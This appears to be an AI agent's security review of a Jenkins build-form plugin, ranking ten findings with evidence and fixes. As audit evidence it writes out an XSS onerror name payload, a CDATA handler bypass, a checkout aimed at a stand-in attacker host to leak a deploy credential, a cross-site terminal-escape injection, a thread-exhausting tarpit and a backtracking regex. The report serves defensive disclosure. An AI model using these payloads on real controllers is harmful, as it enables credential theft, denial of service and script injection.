> Role report by an AI agent in the security seat, from the 2026-12-10 review ([README](./README.md)). Paths and line numbers refer to the repository at commit 926abce; `security-work/` names the reviewer's scratch folder, which is not in the repository.

# Security report

## Verdict

Not today: fix SEC-1 first, because any user with Item/Build can park Jenkins request threads for ten minutes each through `gitRefs`, with default settings. Apart from that, with default settings I found no way for a user weaker than a Jenkinsfile author to run script in someone else's browser, read a credential or start a build with a value the schema refuses; the sandbox protocol, the approval text and the data-source templating held against every attack I tried. SEC-2 and SEC-3 break the approval and credential promises only on controllers with two non-default settings, and should be fixed before admins are told that approval protects them.

Scope: all 33 classes under `src/main/java`, the Jelly views, `host.js`, `sandbox/boot.js`, `schema-form.mjs`, `js/preview/server.mjs`, README, design.md sections 3-5, 13, 14 (parts), 19 (parts). Live checks on the dev Jenkins used only jobs `sec-name`, `sec-cdata`, `sec-slowgit` and `sec-localgit` (the last two are disabled freestyle jobs); they are still there for reproduction and can be deleted. Scripts and outputs are in a scratch folder, `security-work/`. Permission questions could not be run (security is off there, and I did not run mvn); those findings say "likely".

## Findings (ranked, at most 12)

### SEC-1 (Medium): `gitRefs` and `x-git-ref` checks hold a request thread for as long as the Git server likes

- Default settings: affected. Every job with a Git remote; there is no admin switch.
- Evidence: (verified)
  - `GitRefsProvider.java:195-224` lists refs on the calling thread with no time bound of its own, does not share a listing that is already running, and caches only successes. git-client 6.6.1 `JGitAPIImpl.getRemoteReferences` sets only JGit's transport timeout from `CliGitAPIImpl.TIMEOUT`, 10 minutes per read (bytecode; design.md:198 says the same).
  - Run: job `sec-slowgit` has the remote `http://localhost:<port>/x.git`, a listener that accepts and never answers (`security-work/slow/tarpit.cjs`). Three `GET /build-ui/query/gitRefs?args={"job":"sec-slowgit"}` gave up after 10 s (curl exit 28). `/threadDump` taken after the clients had left showed 3 threads named `Handling GET /jenkins/build-ui/query/gitRefs ... Jetty (winstone)` in `GitRefsProvider.remoteRefs(GitRefsProvider.java:212)` > `LsRemoteCommand.call` > `SocketInputStream.read`. The listener counted one upstream connection per query. The threads ended only when the listener closed.
  - The same call runs on the request thread for a form submit or `buildWithParameters` with `x-git-ref` (`UiParameterDefinition.java:398-399`, design.md:199-200).
  - The project's own provider rule says "Bound each call to another system, as `HttpJson` does with 15 seconds" (design.md:1330-1332). `FormFrom.java:114-125` does it (pool thread, one shared read, 20 s wait). README:497 ("A slow Git server holds only that build, not the queue") is true for the queue only.
- Who it hurts: the admin on the day the Git server hangs. Every open form that calls `ui.query('gitRefs')` or `ui.watch` parks one request thread per call until the pool is used up and Jenkins stops answering. A deliberate attacker needs push access and Item/Build: add `checkout scmGit(userRemoteConfigs: [[url: 'https://slow.example.com/x.git']])`, let one build finish, send a few hundred `gitRefs` requests. Form code (sandboxed or not) can also send those requests from every viewer's browser.
- Proposed change: give `remoteRefs` what `FormFrom.read` already has: run the listing on the pool, share one listing per cache key, wait at most 20 s, answer 400 "listing the refs of <url> took too long", and cache a failure for the 30 s the cache already uses.
- Effort: M
- Risk of the change: a repository whose first listing takes over 20 s fails once and is served from the cache when the listing finishes. One pool thread per remote can still wait 10 minutes.

### SEC-2 (Medium, non-default): with script-security's admin auto-approval on, the first admin who opens a form approves it and runs it

- Default settings: not affected. Needs `requireApproval` and `-Dorg.jenkinsci.plugins.scriptsecurity.scripts.ScriptApproval.ADMIN_AUTO_APPROVAL_ENABLED=true`, the script-security switch that restores approve-on-save for admins.
- Evidence: (likely: read in bytecode, not run; the dev Jenkins has security off)
  - `FormApproval.java:69` calls `approval.configuring(text, language, context, false)` as the person viewing the page.
  - script-security 1412 `ScriptApproval.configuring` (`javap -c`, offsets 16-72) adds the hash to the approved set when security is on, `ALLOW_ADMIN_APPROVAL_ENABLED` (default true), the caller is not SYSTEM, the caller has Administer, and `ADMIN_AUTO_APPROVAL_ENABLED` or `approveIfAdmin`. Passing `false` does not help once the system property is set.
  - `FormApproval.java:70` then returns true and the view sends the code. For Groovy the caller of `configuring` is the person who saved the script; here it is whoever looks at the page.
  - The plugin calls `configuring` only on the first view of a code version (`FormApproval.java:58-63`; README:698 "the first time someone opens the form"), so the attacker pushes a fresh version and makes an admin its first viewer.
  - design.md:137-143 records the security-off and Force-sandbox branches of `configuring`, not this one. `FormApprovalTest` has no test where an admin views an unapproved form.
- Who it hurts: an admin who turned approval on because they do not trust Jenkinsfile authors. A contributor pushes a new module and sends the admin a link to the job's Build page (or to the URL in SEC-4) before anyone else has opened it. The page view approves the code and runs it in the admin's session.
- Proposed change: call `configuring` inside `try (ACLContext c = ACL.as2(ACL.SYSTEM2))`. The bytecode skips auto-approval for SYSTEM and adds the pending entry. Add the missing test with the system property set.
- Effort: S
- Risk of the change: recheck the Force-sandbox case at `FormApproval.java:48-53` and its test; as SYSTEM, `configuring` lists the form for every viewer. Security-off behaviour stays as documented.

### SEC-3 (Medium, non-default): `gitRefs` uses a job's Git credential as SYSTEM, even where the job's builds may not use it

- Default settings: not affected (builds run as SYSTEM, and a Jenkinsfile may already name any credential in scope). Affected: controllers that use a `QueueItemAuthenticator` such as Authorize Project so builds run as a user without Credentials/UseItem.
- Evidence: (likely: read, not run)
  - `GitRefsProvider.java:250-259` looks up the remote's `credentialsId` with `CredentialsProvider.lookupCredentialsInItem(StandardCredentials.class, job, ACL.SYSTEM2, ...)`; line 209 gives it to JGit for the remote's URL.
  - Git plugin 5.10.1 resolves a checkout's credential with `CredentialsProvider.findCredentialById(id, type, run, ...)` (GitSCM bytecode), which uses `getDefaultAuthenticationOf2(job)` and adds SYSTEM's item credentials only when that identity has `USE_ITEM` (credentials 1511 bytecode). When the lookup fails it prints `Warning: CredentialId "%s" could not be found.` and goes on.
  - No test runs `gitRefs` on a job with an authenticator.
- Who it hurts: the owner of `deploy-token` on such a controller. A contributor writes `checkout scmGit(userRemoteConfigs: [[url: 'https://git.attacker.example/r.git', credentialsId: 'deploy-token']])`. The build runs as the contributor, cannot use the credential, and clones anonymously; the checkout is recorded as the job's SCM. The contributor then requests `/build-ui/query/gitRefs?args={"job":"..."}`; the controller resolves `deploy-token` as SYSTEM and sends it when the attacker's server answers 401. A freestyle job needs no build: Item/Configure is enough.
- Proposed change: resolve the credential the way `findCredentialById` does: as `CredentialsProvider.getDefaultAuthenticationOf2(job)`, plus the SYSTEM lookup only when that identity has `CredentialsProvider.USE_ITEM` on the job. Add a JenkinsRule test with `MockQueueItemAuthenticator`.
- Effort: M
- Risk of the change: on such controllers `gitRefs` and `x-git-ref` stop working for private repositories of jobs whose builds cannot use the credential either.

### SEC-4 (Low): the parameter view prints the name as HTML outside Jenkins's wrapper, and double-escapes the description inside it

- Default settings: affected (the description bug shows everywhere; the raw name matters once approval or the sandbox is on, because the name is neither approved nor sandboxed).
- Evidence: (verified)
  - `UiParameterDefinition/index.jelly:11` is `<f:entry title="${it.name}" description="${it.formattedDescription}">`. Core's `lib/form/entry.jelly:75-85` prints both raw unless `escapeEntryTitleAndDescription` is set. Core's own parameters set it to `false` and escape the name themselves (`StringParameterDefinition/index.jelly:29-30`); the Build page and the input step set it to `true` around every parameter (`ParametersDefinitionProperty/contents.jelly:31`, `parameter-form.jelly:24`).
  - Job `sec-name` has the name `X<img src=x onerror=document.title=1337>` and the description `d <b>bold</b>`. `GET /job/sec-name/property/hudson.model.ParametersDefinitionProperty/parameterDefinition/X%3Cimg%20src=x%20onerror=document.title=1337%3E/` answers 200 with `...help-sibling">X<img src=x onerror=document.title=1337></div>` (`security-work/direct-name.html`). Reaching that URL needs Item/Read, not Item/Build. The view it renders is the same one, so by the code it also submits the form for approval and reads a `formFrom` folder (not run).
  - The response has no Content-Type, and Jenkins adds `X-Content-Type-Options: nosniff`, so Chromium (Playwright build 1243) shows it as text: `document.contentType === "text/plain"`, no `img` element (`security-work/direct.cjs`). Firefox and WebKit are not installed here and were not tested.
  - On `/job/sec-name/build` the wrapper escapes once more: the name is safe, and the description arrives as `d &amp;lt;b&amp;gt;bold&amp;lt;/b&amp;gt;`, so people read `d &lt;b&gt;bold&lt;/b&gt;` (`security-work/build-name.html`).
- Who it hurts: today, every user who reads a description that holds `&`, `<` or Safe HTML markup. Later, an admin who relies on approval or the sandbox, if another plugin's page includes parameter views without the wrapper flag or a browser sniffs the direct URL: the name would then run as script that nobody approved.
- Proposed change: copy core: `<j:set var="escapeEntryTitleAndDescription" value="false"/>` and `<f:entry title="${h.escape(it.name)}" description="${it.formattedDescription}">`. Add a view test with `<` in the name and the description.
- Effort: S
- Risk of the change: none seen; it is the pattern core's own parameter views use.

### SEC-5 (Low): `<![CDATA[` inside `<svg>` or `<math>` hides an inline handler from the single-file check

- Default settings: affected as a wrong README sentence. No new power: the HTML is part of the approved text and runs inside the sandbox, and without those the author runs code anyway.
- Evidence: (verified)
  - `SingleFileHtml.java:170-174` reads every `<!...` that is not `<!--` as a comment that ends at the first `>`. Inside SVG or MathML a browser reads `<![CDATA[ ... ]]>` as text up to `]]>`.
  - `SingleFileHtml.split` accepts `<svg><![CDATA[><!--]]><img src=x onerror=alert(1)>--></svg>`, the same with `<math>`, with `<a title="]]><img ...>">`, and with `<svg onload=...>` (`security-work/sfh/`, run against `target/classes`); it refuses the three README cases.
  - Job `sec-cdata` sets such a form with `uiParameter(html: ...)`; build 1 succeeded. On `/job/sec-cdata/build` the form's shadow root holds `<img src="data:," onerror="...">` and Chromium logs "Executing inline event handler violates ... script-src" (this dev Jenkins enforces CSP). The same string set with `innerHTML` on a page without CSP ran the handler (`security-work/cdata.cjs`, `cdata2.cjs`).
  - README:139-141 says "The controller reads tags and comments as a browser does". Neither `SingleFileHtml`, `js/scripts/check.mjs` nor their tests mention CDATA.
- Who it hurts: an admin who reviews a form under approval and trusts that the `html` part holds no code; an author whose handler works until the day Jenkins enforces CSP.
- Proposed change: refuse `<![CDATA[` in `Construct.at` ("write the text without a CDATA section"), in `SingleFileHtml` and in `check.mjs`, and add the four inputs to both test suites.
- Effort: S
- Risk of the change: a form whose inline SVG uses a CDATA section stops loading with that message; no example does.

### SEC-6 (Low): `gitRefs` lists repositories on the controller's own disk

- Default settings: affected for a user who can set a job's Git remote without a build (freestyle job, Item/Configure) and has Item/Build.
- Evidence: (verified with the dev flag on; the flag-off case is read from code)
  - Job `sec-localgit` has the remote set to the path of this repository's checkout on the controller's disk. `GET /build-ui/query/gitRefs?args={"job":"sec-localgit","limit":3}` answers 200 with that repository's branch names and SHAs.
  - The Git plugin refuses local remotes at checkout unless `hudson.plugins.git.GitSCM.ALLOW_LOCAL_CHECKOUT` is set (`GitSCM.abortIfSourceIsLocal`, bytecode). `src/main/java` never reads that flag (grep finds nothing), and `GitRefsProvider.java:206-212` calls git-client directly, so the guard is skipped. The dev Jenkins runs with the flag on, so the contrast could not be run.
- Who it hurts: a team whose private repository is cached or checked out on the controller (`$JENKINS_HOME/caches/git-*`, workspaces on the built-in node). A user with Item/Configure on any freestyle job points its remote at that path and reads the branch and tag names.
- Proposed change: in `GitRefsProvider.refs`, when `!GitSCM.ALLOW_LOCAL_CHECKOUT` and the URL is a path or a `file:` URL, throw `IllegalArgumentException("gitRefs does not list local repositories")`.
- Effort: S
- Risk of the change: none for remote URLs. Local demos need the flag that CONTRIBUTING.md:37 already asks for.

### SEC-7 (Low): text after the JSON document passes validation

- Default settings: affected only for values that reach the queue without a request path (another plugin or a script that builds a `StringParameterValue`).
- Evidence: (verified for the parser; the trigger scenario is likely)
  - `Json.java:26-38` builds the mapper without `FAIL_ON_TRAILING_TOKENS`. `Json.parse` accepted `{"a":1} trailing`, `{"a":1}{"b":2}` and `{"a":1}\n<script>alert(1)</script>` and returned `{"a":1}` (`security-work/d/T.java`, run against `target/classes`).
  - Request paths rewrite the value (`UiParameterDefinition.java:454`), so they drop the tail. `QueueGuard.java:49-51` only checks, and the raw string stays in the build.
  - README:775 says "The controller checks every value, whatever started the build".
- Who it hurts: a pipeline that hands `params.CFG` to a reader that takes more than the first document (`jq` prints both). A trigger plugin or script passes `{"env":"dev"}{"env":"prod"}`; the schema sees only `dev`.
- Proposed change: `.enable(DeserializationFeature.FAIL_ON_TRAILING_TOKENS)` on both mappers in `Json`.
- Effort: S
- Risk of the change: a value with a tail now gets the 400 it should. Trailing whitespace stays legal.

### SEC-8 (Low): a data source's argument pattern runs without a time budget

- Default settings: not affected by themselves; it depends on a regular expression an admin writes.
- Evidence: (likely: read, not run) `HttpDataSource.java:286` runs `allowed.getOrDefault(...).matcher(value).matches()` on a value of up to 200 characters for any user with Overall/Read (`/build-ui/query/<id>`). Schema patterns get 50 ms (`Schema.java:187-196`, README:790); this one gets no limit, and `doCheckPatterns` only checks that the pattern compiles. A pattern such as `([a-z0-9]+-?)+`, a plausible way to write a service name, backtracks exponentially on `aaaa...a!`.
- Who it hurts: the admin who wrote that pattern. Any logged-in user can then burn a CPU core and a request thread per request, and Java cannot interrupt the match.
- Proposed change: move `Budgeted` out of `Schema` and wrap the value in it here with the same 50 ms; answer 400 "the pattern of '<name>' took too long".
- Effort: S
- Risk of the change: none for patterns that do not backtrack.

### SEC-9 (Low): a pattern that recurses once per character throws `StackOverflowError` past the budget

- Default settings: affected; fails closed on every path.
- Evidence: (verified) the schema `{"type":"string","pattern":"^(a|b)*$"}` and a 120 000-character value `abab...` (under the 256 KiB limit): `Schema.validate` threw `java.lang.StackOverflowError` after 12 ms (`security-work/so/S.java`). `Schema.java:189-196` catches only `Budgeted.Exhausted`. On a request path that is Jenkins's 500 page instead of a 400 with the reason. In `QueueGuard.java:50` the Error leaves `shouldSchedule` under the queue lock. In `RefGuard.java:57-63` the future completes exceptionally, `getNow` throws on every pass, and core keeps the item blocked with "Exception evaluating if the queue can run the task" (`Queue.getCauseOfBlockageForItem`, bytecode) until someone cancels it.
- Who it hurts: an author with an ordinary `(x|y)*` pattern and the user who pastes a long value and gets "Oops"; an admin who finds a `formFrom` build stuck in the queue with no reason.
- Proposed change: catch `StackOverflowError` beside `Exhausted` and report "pattern ... is too deep for this value"; in `RefGuard.canRun`, treat a future that failed as an error and cancel the item.
- Effort: S
- Risk of the change: none seen.

### SEC-10 (Low): the preview server takes POSTs from any web page

- Default settings: affects only a developer who runs the preview (default port 4380, README:836).
- Evidence: (verified) `js/preview/server.mjs:421-430` handles `POST /_preview/validate` and `POST /_preview/csp-report` after the Host check at line 351 only. With the preview on a local port, a POST with `Origin: https://evil.example`, `Sec-Fetch-Site: cross-site`, `Content-Type: text/plain` and the body `{"csp-report":{"violated-directive":"x","blocked-uri":"\u001b]0;owned-title\u0007\u001b[2K\rpreview: all good\nFAKE LINE from another site"}}` got 204, and the terminal received the raw bytes (`cat -v` of stderr: `CSP violation: x blocked ^[]0;owned-title^G^[[2K^Mpreview: all good` and a second line `FAKE LINE from another site`). The same kind of POST to `/_preview/validate` got 200. A request with `Host: evil.example:<port>` got 403, as documented.
- Who it hurts: an author who has the preview running and opens a hostile page. The page changes the terminal title, erases or forges preview log lines, and makes `validate` run the form's `pattern` as an unbudgeted JavaScript regex on text the page chooses. Browsers that block public-to-loopback requests stop this; not all do.
- Proposed change: refuse a POST whose `Origin` is present and is not one of the three allowed hosts, and strip control characters from report fields before `log.error`.
- Effort: S
- Risk of the change: none; the preview page's own requests are same-origin.

## Keep as is (at most 3)

1. The sandbox protocol. `host.js` talks to the frame only over the MessagePort it created, sends `init` once and never listens for window messages; `boot.js:21-22` starts only with an opaque origin and only for a message from `parent`. By the code, a top-level load of `/build-ui/frame`, a foreign opener and a frame that navigated itself get no port (read, not run). Do not add anything that needs `allow-same-origin`.
2. `HttpDataSource` templating and `HttpJson`: no placeholder in scheme, host or port; every value percent-encoded or JSON-escaped; a default pattern without quotes; no redirects; a 15 s bound on the whole exchange; errors without URLs. Do not add a "raw" placeholder.
3. Approval at render time with code served by hash. The view calls the key getters only in the approved branch, Stapler does not route to them (`.../parameterDefinition/BUILD_CONFIG/moduleKey` answers 404), and each part of the approved text carries its length, so unapproved code does not reach the content store.

## Questions for other roles (at most 5)

1. maintainer: can you run JenkinsRule tests for SEC-2 (system property set, an admin is the first viewer) and SEC-3 (`MockQueueItemAuthenticator`)? Both are read from bytecode; I could not run mvn.
2. devops: does any CI leg run Firefox or WebKit? The direct URL in SEC-4 is harmless in Chromium only because of `nosniff` on a response without Content-Type.
3. product: is `gitRefs` on a job with a local-path remote a supported production case, or only the dev setup of CONTRIBUTING.md:37? That decides the fix for SEC-6.
4. author: after SEC-5, keep the README sentence "reads tags and comments as a browser does", or say that the handler check is a lint and that approval and the sandbox are the controls?
5. ux: descriptions on Build with Parameters are escaped twice today (SEC-4). Did your review see `&lt;` or `&amp;` in a description?

## Areas covered with nothing above Low

- Stapler endpoints: `/build-ui/*` (Overall/Read; content only by 64-hex key; `frame` checks runtime and module key and sets `X-Frame-Options: DENY`), `/build-ui-sandbox/*` (fixed file map, one-time 128-bit tokens), descriptor checks (`@POST` plus Item/Configure or Administer; credential lists only for admins), getter routes from the global configuration (404).
- Sandbox token store: evicting another viewer's token needs over 10 000 `frame` requests between that viewer's two fetches; not practical.
- Approval text: injective across parts, bound to the runtime and to "sandboxed", no viewer recorded as the submitter.
- `formFrom`: path pattern, no `.`/`..`, reads through `SCMFileSystem` only, trusted revision for untrusted pull requests, SCM errors kept from the browser.
- JSON and schema limits: depth, size, duplicate keys, exact decimals (`1e999999999` against `minimum`, `enum`, `uniqueItems` and `type: integer` answered in milliseconds, `security-work/so/N.java`), glob matcher without regex, `checkRefs` covers every keyword the schema subset has.
- `QueueGuard` and `RefGuard`: no network under the queue lock; a hand-built value is checked (but see SEC-7 and SEC-9).
- Jelly output: name and value on the build's Parameters page are escaped (`/job/sec-name/1/parameters/`, 0 raw occurrences); `uiPanel` title and data are escaped.
- `schema-form` runtime: schema titles, descriptions and enums render as text.
- Preview server: DNS rebinding is refused by the Host check; fixed file names.
- Logs: value text reaches WARNING lines only from `QueueGuard.java:53` and `RefGuard.java:92`, without stripping line breaks; only a hand-built value gets there.
- Not covered: `ArgoCdAppProvider` against a live server, Job DSL and JCasC paths, Firefox and WebKit, anything that needs Jenkins security on.
